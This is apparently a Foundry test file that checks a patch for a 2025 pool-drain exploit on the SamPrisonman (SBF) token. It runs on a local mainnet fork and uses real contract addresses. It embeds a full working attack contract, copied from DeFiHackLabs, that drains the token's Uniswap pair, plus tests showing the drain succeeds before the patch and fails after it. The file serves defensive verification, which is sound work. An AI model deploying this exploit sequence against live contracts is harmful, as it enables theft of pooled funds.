// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SamPrisonman (SBF) pool drain (Ethereum, March 2025).
//
// The fix (patch/fix.diff): marketAndTIFFs() no longer calls the hidden contract at
// storage slot 0x52 and no longer writes `_balances[sender] = result - amount`; it
// debits the sender's real balance with checked arithmetic. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/SamPrisonman.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-03-UNI_exp --match-path test/UNI_patch.sol -vv

interface ISBF {
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IRouter {
    function swapExactTokensForETHSupportingFeeOnTransferTokens(uint256, uint256, address[] calldata, address, uint256)
        external;
    function swapExactETHForTokensSupportingFeeOnTransferTokens(uint256, address[] calldata, address, uint256)
        external
        payable;
}

interface IPair {
    function skim(address to) external;
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
}

address constant SBF = 0xdDF309b8161aca09eA6bBF30Dd7cbD6c474FF700;
address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
address constant PAIR = 0x76EA342BC038d665e8a116392c82552D2605edA1;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant PRIMER = 0xaCa4263fFddA9E60C7260AAbA08c2b8F80D63cB1;
address constant ATTACKER = 0x97d8170e04771826A31C4c9B81E9f9191a1C8613;

/// The DeFiHackLabs attack from test/UNI_exp.sol (AttackerC), copied verbatim so it can
/// run against both versions of the token.
contract UNIAttacker {
    constructor() payable {
        (bool s1,) = PRIMER.call(abi.encodeWithSelector(bytes4(0x4f49cd31)));
        s1;

        address[] memory path = new address[](2);
        path[0] = WETH;
        path[1] = SBF;
        (bool s2,) = ROUTER.call{value: address(this).balance}(
            abi.encodeWithSelector(
                IRouter.swapExactETHForTokensSupportingFeeOnTransferTokens.selector, 0, path, address(this), block.timestamp
            )
        );
        s2;

        (bool s3,) = PAIR.call(abi.encodeWithSelector(IPair.skim.selector, PAIR));
        s3;

        (bool s4,) = SBF.call(abi.encodeWithSelector(ISBF.transfer.selector, PAIR, uint256(1)));
        s4;

        (bool s5,) = PAIR.call(abi.encodeWithSelector(IPair.sync.selector));
        s5;

        uint256 bal = 0;
        (bool s6, bytes memory r6) = SBF.call(abi.encodeWithSelector(ISBF.balanceOf.selector, address(this)));
        if (s6 && r6.length >= 32) {
            bal = abi.decode(r6, (uint256));
        }

        (bool s7,) = SBF.call(abi.encodeWithSelector(ISBF.approve.selector, ROUTER, type(uint256).max));
        s7;

        address[] memory path2 = new address[](2);
        path2[0] = SBF;
        path2[1] = WETH;
        (bool s8,) = ROUTER.call(
            abi.encodeWithSelector(
                IRouter.swapExactTokensForETHSupportingFeeOnTransferTokens.selector,
                bal,
                0,
                path2,
                tx.origin,
                block.timestamp
            )
        );
        s8;
    }

    receive() external payable {}
}

contract UNIPatchTest is Test {
    uint256 constant SEED = 4e-15 ether; // 4000 wei, as in the PoC
    string constant PATCHED_RUNTIME = "patch/runtime/0xddf309b8161aca09ea6bbf30dd7cbd6c474ff700.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 21992033);
        deal(ATTACKER, SEED);
        vm.label(SBF, "SamPrisonman");
        vm.label(PAIR, "SBF/WETH pair");
    }

    function _applyPatch() internal {
        vm.etch(SBF, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (uint256 pairWethBefore) {
        pairWethBefore = IERC20Min(WETH).balanceOf(PAIR);
        vm.startPrank(ATTACKER, ATTACKER);
        // CREATE2 with a fixed salt: the fork state already has code at the attacker's next
        // CREATE address (the original testPoC fails with CreateCollision for that reason).
        new UNIAttacker{value: SEED, salt: bytes32(uint256(0x5bf))}();
        vm.stopPrank();
    }

    /// Control: the original token lets the attack zero the pair's SBF reserve and drain the WETH.
    function test_vulnerable_poolDrained() public {
        uint256 pairWethBefore = _attack();
        (, uint112 r1,) = IPair(PAIR).getReserves();
        emit log_named_decimal_uint("vulnerable: attacker ETH", ATTACKER.balance, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", IERC20Min(WETH).balanceOf(PAIR), 18);
        emit log_named_uint("vulnerable: pair SBF reserve after", r1);
        assertGt(ATTACKER.balance, 6.5 ether, "vulnerable pool should be drained");
    }

    /// The same attack against the patched token: no profit, the pool keeps its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (, uint112 r1Before,) = IPair(PAIR).getReserves();
        uint256 pairSbfBefore = ISBF(SBF).balanceOf(PAIR);
        uint256 pairWethBefore = _attack();
        (uint112 r0, uint112 r1,) = IPair(PAIR).getReserves();
        emit log_named_uint("patched: attacker ETH (wei)", ATTACKER.balance);
        emit log_named_decimal_uint("patched: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("patched: pair WETH after", IERC20Min(WETH).balanceOf(PAIR), 18);
        emit log_named_uint("patched: pair SBF reserve before", r1Before);
        emit log_named_uint("patched: pair SBF reserve after", r1);
        assertLe(ATTACKER.balance, SEED, "attacker must not profit");
        assertGe(IERC20Min(WETH).balanceOf(PAIR), pairWethBefore, "pool must keep its WETH");
        assertEq(uint256(r0), IERC20Min(WETH).balanceOf(PAIR), "WETH reserve matches balance");
        // The pair's SBF was never overwritten: it sent X to the attacker, got 1 back from
        // transfer(pair, 1) and X - 1 from the final sell, so it ends where it started.
        assertEq(ISBF(SBF).balanceOf(PAIR), pairSbfBefore, "pair SBF balance only moved honestly");
        assertEq(uint256(r1), pairSbfBefore, "SBF reserve is the real balance");
    }

    /// The patched token still works: holders can buy, transfer and sell, balances move by
    /// exactly the amount, and a transfer above the sender's balance reverts.
    function test_patched_transfersAndSwapsStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.deal(alice, 0.1 ether);

        address[] memory buy = new address[](2);
        buy[0] = WETH;
        buy[1] = SBF;
        vm.prank(alice);
        IRouter(ROUTER).swapExactETHForTokensSupportingFeeOnTransferTokens{value: 0.1 ether}(
            0, buy, alice, block.timestamp
        );
        uint256 bought = ISBF(SBF).balanceOf(alice);
        assertGt(bought, 0, "alice bought SBF");
        emit log_named_decimal_uint("alice bought SBF", bought, 18);

        uint256 half = bought / 2;
        vm.prank(alice);
        ISBF(SBF).transfer(bob, half);
        assertEq(ISBF(SBF).balanceOf(alice), bought - half, "alice debited by exactly the amount");
        assertEq(ISBF(SBF).balanceOf(bob), half, "bob credited");

        vm.prank(bob);
        vm.expectRevert(stdError.arithmeticError);
        ISBF(SBF).transfer(alice, half + 1); // more than bob holds

        // Selling goes through transferFrom -> _transfer with the pair as recipient.
        address[] memory sell = new address[](2);
        sell[0] = SBF;
        sell[1] = WETH;
        uint256 aliceSbf = ISBF(SBF).balanceOf(alice);
        vm.startPrank(alice);
        ISBF(SBF).approve(ROUTER, type(uint256).max);
        IRouter(ROUTER).swapExactTokensForETHSupportingFeeOnTransferTokens(aliceSbf, 0, sell, alice, block.timestamp);
        vm.stopPrank();
        assertEq(ISBF(SBF).balanceOf(alice), 0, "alice sold everything");
        assertGt(alice.balance, 0.045 ether, "fair price: about half the ETH back");
        assertLt(alice.balance, 0.1 ether, "no free ETH: less than alice paid for all of it");
        emit log_named_decimal_uint("alice ETH after selling half", alice.balance, 18);

        (, uint112 r1,) = IPair(PAIR).getReserves();
        assertEq(uint256(r1), ISBF(SBF).balanceOf(PAIR), "SBF reserve stays equal to the pair's balance");
    }
}
